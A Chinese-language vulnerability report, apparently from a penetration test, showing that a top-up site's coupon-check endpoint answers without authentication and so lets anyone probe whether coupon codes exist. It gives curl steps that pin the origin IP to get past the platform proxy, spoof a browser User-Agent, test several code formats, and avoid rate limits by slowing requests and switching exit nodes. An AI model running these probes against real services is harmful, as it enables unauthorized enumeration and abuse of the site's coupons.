# 代充站 POST /api/order/check-coupon 零鉴权券码存在性 oracle

## 一句话

`POST /api/order/check-coupon` 无 Cookie / Token / 签名即进入券码查库逻辑：空体 → 400「请求数据不能为空」；任意假券码 → 404 `{"available":false,"coupon_code":"<回显>","message":"券码不存在","query_not_found":true}`；GET → 405 `Allow: OPTIONS, POST`。三档合起来证明它是**真实注册路由 + 真实查库**，构成零鉴权券码存在性 oracle（可对券码空间做存在性枚举）。**不是**批量导出：不回吐归属账号 / 面额 / 有效期 / 使用记录 / 订单号，也没有分页/列表接口。

## 前置条件

- 零账号、零 Cookie、零 Token、零 Authorization、零签名头；
- 域名直连常被 RST / TLS EOF ⇒ 必须 `--connect-to <domain>:443:<origin-ip>:443` 钉源站，并带 `Host`（由 URL 自动带）；
- 必须**浏览器 UA**（源站有按 UA 分流的伪成功桩，curl 默认 UA 会得到 `200/16B {"success":true}` 的假阳性）；
- `--noproxy '*'` 直连；串行、间隔 ≥2s；只做点值抽样。

## 复现步骤

### S0 通道自证

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -k -A "$UA" --connect-to <domain>:443:<origin-ip>:443)
curl "${C[@]}" "https://<domain>/api/health"
# 期望：200 + {"release_version":"prod-YYYYMMDD-HHMMSS","environment":"production"}
```

> 换出口节点时，**每节点 pre/post 各打一发 `/api/health`** 作为开窗判据（同一构建才允许把结论跨节点合并）。

### S1 参数层可达（空体）

```bash
curl "${C[@]}" -H 'Content-Type: application/json' \
  -X POST "https://<domain>/api/order/check-coupon" -d '{}'
# → HTTP 400 / 61B  {"error":"请求数据不能为空"}
```

命中的是**参数校验层**而不是鉴权层 ⇒ 该路由无鉴权中间件。

### S2 主判据（真实查库）

```bash
curl "${C[@]}" -H 'Content-Type: application/json' \
  -X POST "https://<domain>/api/order/check-coupon" \
  -d '{"coupon_code":"1111-ZZQ2-PROBE"}'
# → HTTP 404 / 117B
#   {"available":false,"coupon_code":"1111-ZZQ2-PROBE","message":"券码不存在","query_not_found":true}
```

**换 4 种格式各发一次**（UUID 式 / 分段式 / 纯数字 / 短串）：

```bash
for C2 in "PROBE-<uuid>" "1111-ZZQ2-PROB" "1111" "1111-RATE-PRB1"; do
  curl "${C[@]}" -H 'Content-Type: application/json' \
    -X POST "https://<domain>/api/order/check-coupon" -d "{\"coupon_code\":\"$C2\"}"
done
```

判据（三条同时看）：

1. 响应体**逐字回显所提交的 `coupon_code`**；
2. `available` 恒 `false`，`query_not_found:true`；
3. **体长随券码长度变化**（107B / 117B / 145B…）⇒ 形态追随输入，是确定性查库结果，不是统一兜底页。

### S3 路由真实性旁证

```bash
curl "${C[@]}" "https://<domain>/api/order/check-coupon"     # GET
# → 405 + Allow: OPTIONS, POST
```

⇒ 不是 catch-all、不是 404 桩（桩不会给 `Allow`）。

### S4 前端契约旁证（离线，零请求）

拉主 bundle，grep：

```bash
grep -oE 'checkCoupon:"[^"]+"' app.js      # → "/order/check-coupon"
grep -oE 'queryCoupons:"[^"]+"' app.js     # → "/order/coupons"
```

若前端模块白名单里明确把「404 且 `query_not_found===true`」判为**正常业务态**，则该 404 是设计内响应，不是异常兜底 —— 这一点把"404"从"路径不存在"里彻底排除。

## 判据清单

1. 空体 400「请求数据不能为空」（进到参数层 = 无鉴权中间件）；
2. 假券码 404 + 回显 `coupon_code` + `available:false` + `query_not_found:true`；
3. 体长随机型（券码长度）变化，而非固定长度兜底体；
4. 同路径 GET → 405 + `Allow: OPTIONS, POST`（真实注册路由）；
5. 前端 bundle 存在该常量，且把该 404 形态列入正常业务白名单。

## 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 任意路径都 200/16B `{"success":true}` | 命中按 User-Agent 分流的伪成功桩；换浏览器 UA（这是该类源站第一假阳性来源） |
| TLS EOF / curl 000 | 走了记录/平台代理；改 `--connect-to` 直连源站 IP |
| 405 但 `Allow: GET, HEAD` | 打到了静态兜底或 WAF 层；复核 Host/SNI 与源站 IP |
| 所有码都回同一固定体、且不回显码 | 可能是前端桩/假接口；用「体长随机型变化」这条判据否掉 |
| 404 但无 `query_not_found` 字段 | 不是同一实现/版本；换构建后重测或改变量名 |
| 429 / 挑战页 | 高频触发防护；降到 ≥2s 串行、换出口 |
| 想批量导出归属/面额 | 该接口**没有**这些字段；别再猜参数名，转打其它读路径 |

## 影响边界

- 坐实：零鉴权券码**存在性** oracle，真实查库（形态随输入确定性变化），观测内无频率限制。
- 未坐实：不返回归属账号 / 面额 / 有效期 / 使用记录 / 订单号；无分页或列表接口；未提交任何真实券码、未领券、未建单、未改状态。
- 定级参考：**low**（若后续发现码空间规则可批量命中真实码，再上调到 medium）。
- 限流观测：同节点连续 3 发同形 404/117B，无 429、无 `Retry-After`、无延迟递增；样本仅 3 发，**不作限流定论**。